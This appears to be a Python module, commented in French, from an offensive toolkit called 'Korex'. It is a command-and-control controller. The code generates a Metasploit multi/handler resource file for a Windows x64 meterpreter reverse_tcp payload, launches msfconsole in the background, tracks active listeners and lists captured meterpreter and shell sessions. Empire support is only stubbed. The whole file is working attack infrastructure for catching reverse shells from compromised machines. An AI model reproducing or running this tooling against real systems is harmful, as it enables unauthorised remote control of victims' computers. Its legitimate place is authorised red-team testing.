#!/usr/bin/env python3
# Korex - C2 Controller Module

import os
import sys
import time
import signal
import subprocess
import argparse
from typing import List, Dict, Any, Optional
from datetime import datetime

from utils.ascii_art import (
    show_module_banner,
    print_color,
    print_success,
    print_error,
    print_info,
    print_warning,
    clear_screen
)
from utils.helpers import (
    validate_ip,
    validate_port,
    ensure_dir,
    get_timestamp
)
from utils.subprocess_wrapper import safe_subprocess, check_tool_available, run_in_background
from utils.logger import log
from core.config_manager import ConfigManager

class C2Controller:
    """
    Gestionnaire de C2 (Command & Control)
    Supporte Metasploit, Empire, Covenant
    """
    
    def __init__(self):
        """Initialisation du contrôleur C2"""
        self.config = ConfigManager()
        self.name = "C2 Controller"
        self.description = "Gestion des listeners C2"
        
        # Listeners actifs
        self.listeners = []
        self.listener_id = 1
        
        # Frameworks disponibles
        self.frameworks = {
            'metasploit': {
                'name': 'Metasploit',
                'check': lambda: check_tool_available('msfconsole'),
                'start': self.start_metasploit_listener,
                'stop': self.stop_metasploit_listener,
                'list': self.list_metasploit_sessions
            },
            'empire': {
                'name': 'Empire',
                'check': lambda: check_tool_available('empire'),
                'start': self.start_empire_listener,
                'stop': self.stop_empire_listener,
                'list': self.list_empire_sessions
            }
        }
    
    def run(self):
        """Point d'entrée principal en mode interactif"""
        clear_screen()
        show_module_banner('c2')
        
        while True:
            self.show_menu()
            choice = input("\nC2 > ").strip().lower()
            
            if choice in ['back', 'b', '0']:
                break
            elif choice in ['1', 'list']:
                self.list_listeners()
            elif choice in ['2', 'start']:
                self.start_listener_interactive()
            elif choice in ['3', 'stop']:
                self.stop_listener_interactive()
            elif choice in ['4', 'sessions']:
                self.show_sessions()
            elif choice in ['5', 'status']:
                self.check_status()
            elif choice in ['help', 'h']:
                self.show_help()
            else:
                print_error(f"Option invalide: {choice}")
    
    def show_menu(self):
        """Affiche le menu du module"""
        print_color("""
     ═══════════════════════════════════════════════
                    C2 CONTROLLER MENU              
     ═══════════════════════════════════════════════
                                                    
       [1] 📋 Lister les listeners                  
       [2] ▶️ Démarrer un listener                  
       [3] ⏹️ Arrêter un listener                   
       [4] 👥 Voir les sessions                     
       [5] 🔍 Vérifier le statut des frameworks     
                                                    
       [0] 🔙 Retour                                 
       [help] ❓ Aide                                
                                                    
     ═══════════════════════════════════════════════
        """, "yellow")
    
    def check_status(self):
        """Vérifie le statut des frameworks installés"""
        print_info("Vérification des frameworks C2:")
        
        for fw_id, fw_info in self.frameworks.items():
            if fw_info['check']():
                print_success(f"  • {fw_info['name']}: installé")
            else:
                print_warning(f"  • {fw_info['name']}: non installé")
    
    def list_listeners(self):
        """Liste tous les listeners actifs"""
        if not self.listeners:
            print_warning("Aucun listener actif")
            return
        
        print_color("\n📋 LISTENERS ACTIFS:", "cyan", True)
        print("-" * 60)
        print(f"{'ID':<5} {'Framework':<15} {'LHOST':<15} {'LPORT':<8} {'Status':<10}")
        print("-" * 60)
        
        for listener in self.listeners:
            print(f"{listener['id']:<5} {listener['framework']:<15} "
                  f"{listener['lhost']:<15} {listener['lport']:<8} "
                  f"{listener['status']:<10}")
    
    def start_listener_interactive(self):
        """Démarre un listener en mode interactif"""
        print_info("Démarrage d'un listener")
        
        # Choisir le framework
        print_color("\n📌 Framework:", "yellow")
        fw_list = list(self.frameworks.keys())
        for i, fw in enumerate(fw_list, 1):
            status = "✓" if self.frameworks[fw]['check']() else "✗"
            print(f"  [{i}] {fw.capitalize()} {status}")
        
        fw_choice = input("Choix: ").strip()
        try:
            fw_idx = int(fw_choice) - 1
            framework = fw_list[fw_idx]
        except:
            print_error("Choix invalide")
            return
        
        # Vérifier que le framework est installé
        if not self.frameworks[framework]['check']():
            print_error(f"{framework} n'est pas installé")
            return
        
        # Demander LHOST
        default_lhost = self.config.get('PAYLOAD', 'default_lhost')
        lhost = input(f"LHOST [défaut: {default_lhost}]: ").strip() or default_lhost
        
        # Demander LPORT
        default_lport = self.config.get('PAYLOAD', 'default_lport')
        lport = input(f"LPORT [défaut: {default_lport}]: ").strip() or default_lport
        
        # Démarrer le listener
        self.frameworks[framework]['start'](lhost, lport)
    
    def start_metasploit_listener(self, lhost: str, lport: str, payload: str = None):
        """
        Démarre un listener Metasploit
        
        Args:
            lhost (str): IP d'écoute
            lport (str): Port d'écoute
            payload (str): Type de payload
        """
        if not payload:
            payload = "windows/x64/meterpreter/reverse_tcp"
        
        # Créer un fichier de resource
        rc_content = f"""
use exploit/multi/handler
set payload {payload}
set LHOST {lhost}
set LPORT {lport}
set ExitOnSession false
exploit -j -z
        """
        
        rc_file = f"/tmp/korex_msf_{get_timestamp()}.rc"
        with open(rc_file, 'w') as f:
            f.write(rc_content)
        
        # Lancer msfconsole en arrière-plan
        cmd = ["msfconsole", "-q", "-r", rc_file]
        
        try:
            process = run_in_background(cmd)
            
            listener = {
                'id': f"MSF-{self.listener_id}",
                'framework': 'metasploit',
                'lhost': lhost,
                'lport': lport,
                'payload': payload,
                'pid': process.pid,
                'rc_file': rc_file,
                'status': 'running',
                'started': datetime.now().isoformat()
            }
            
            self.listeners.append(listener)
            self.listener_id += 1
            
            print_success(f"Listener Metasploit démarré sur {lhost}:{lport}")
            print_info(f"ID: {listener['id']}, PID: {process.pid}")
            
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def start_empire_listener(self, lhost: str, lport: str):
        """
        Démarre un listener Empire
        
        Args:
            lhost (str): IP d'écoute
            lport (str): Port d'écoute
        """
        # À implémenter
        print_info("Fonctionnalité Empire à venir...")
    
    def stop_listener_interactive(self):
        """Arrête un listener en mode interactif"""
        if not self.listeners:
            print_warning("Aucun listener actif")
            return
        
        self.list_listeners()
        
        listener_id = input("\nID du listener à arrêter: ").strip().upper()
        
        for listener in self.listeners:
            if listener['id'] == listener_id:
                self.stop_listener(listener)
                return
        
        print_error(f"Listener {listener_id} non trouvé")
    
    def stop_listener(self, listener: Dict):
        """
        Arrête un listener spécifique
        
        Args:
            listener (Dict): Informations du listener
        """
        try:
            # Tuer le processus
            os.kill(listener['pid'], signal.SIGTERM)
            time.sleep(1)
            
            # Nettoyer le fichier RC
            if os.path.exists(listener['rc_file']):
                os.remove(listener['rc_file'])
            
            # Retirer de la liste
            self.listeners.remove(listener)
            
            print_success(f"Listener {listener['id']} arrêté")
            
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def stop_metasploit_listener(self, listener_id: str):
        """Arrête un listener Metasploit spécifique"""
        # À implémenter via msfrpc
        pass
    
    def stop_empire_listener(self, listener_id: str):
        """Arrête un listener Empire spécifique"""
        pass
    
    def show_sessions(self):
        """Affiche les sessions actives de tous les frameworks"""
        print_info("Récupération des sessions actives...")
        
        for fw_id, fw_info in self.frameworks.items():
            if fw_info['check']():
                fw_info['list']()
    
    def list_metasploit_sessions(self):
        """Liste les sessions Metasploit"""
        try:
            # Utiliser msfconsole pour lister les sessions
            cmd = "echo 'sessions -l' | msfconsole -q"
            result = safe_subprocess(cmd, shell=True, timeout=10, capture_output=True)
            
            if result.returncode == 0:
                output = result.stdout
                if 'No active sessions' in output:
                    print_info("  Metasploit: aucune session active")
                else:
                    print_color("\n  METASPLOIT SESSIONS:", "red", True)
                    for line in output.split('\n'):
                        if 'meterpreter' in line or 'shell' in line:
                            print(f"    {line.strip()}")
        
        except Exception as e:
            print_warning(f"  Metasploit: erreur de connexion")
    
    def list_empire_sessions(self):
        """Liste les sessions Empire"""
        # À implémenter
        print_info("  Empire: à implémenter")
    
    def show_help(self):
        """Affiche l'aide du module"""
        print_color("""
    C2 CONTROLLER - AIDE
    ═════════════════════

    Commandes disponibles:
      list      → Lister les listeners actifs
      start     → Démarrer un nouveau listener
      stop      → Arrêter un listener
      sessions  → Voir toutes les sessions
      status    → Vérifier les frameworks installés
      back      → Retour au menu principal
      help      → Cette aide

    Frameworks supportés:
      • Metasploit (✓) - Multiplateforme
      • Empire     (⚠️) - Windows post-ex
      • Covenant   (⚠️) - .NET C2
      • Sliver     (⚠️) - Go C2

    Exemples:
      • Démarrer Metasploit: start → Metasploit
      • Voir sessions: sessions
      • Arrêter: stop → choisir ID
        """, "yellow")
    
    def run_command_mode(self, args: List[str]):
        """
        Mode commande unique
        
        Args:
            args (List[str]): Arguments de la ligne de commande
        """
        parser = argparse.ArgumentParser(description='Contrôleur C2')
        parser.add_argument('--list', action='store_true', help='Lister les listeners')
        parser.add_argument('--start', choices=['metasploit', 'empire'], help='Démarrer un listener')
        parser.add_argument('--stop', help='Arrêter un listener (ID)')
        parser.add_argument('--lhost', help='IP d\'écoute')
        parser.add_argument('--lport', help='Port d\'écoute')
        parser.add_argument('--sessions', action='store_true', help='Voir les sessions')
        
        try:
            parsed = parser.parse_args(args)
            
            if parsed.list:
                self.list_listeners()
            elif parsed.sessions:
                self.show_sessions()
            elif parsed.start:
                if not parsed.lhost or not parsed.lport:
                    print_error("--lhost et --lport requis pour démarrer")
                    return
                
                if parsed.start == 'metasploit':
                    self.start_metasploit_listener(parsed.lhost, parsed.lport)
                elif parsed.start == 'empire':
                    self.start_empire_listener(parsed.lhost, parsed.lport)
            elif parsed.stop:
                # Trouver et arrêter le listener
                for listener in self.listeners:
                    if listener['id'] == parsed.stop:
                        self.stop_listener(listener)
                        return
                print_error(f"Listener {parsed.stop} non trouvé")
        
        except SystemExit:
            pass
        except Exception as e:
            print_error(f"Erreur: {e}")


# Instance globale
_c2 = None

def run():
    """Point d'entrée pour le module"""
    global _c2
    if _c2 is None:
        _c2 = C2Controller()
    _c2.run()

def run_command_mode(args):
    """Mode commande unique"""
    global _c2
    if _c2 is None:
        _c2 = C2Controller()
    _c2.run_command_mode(args)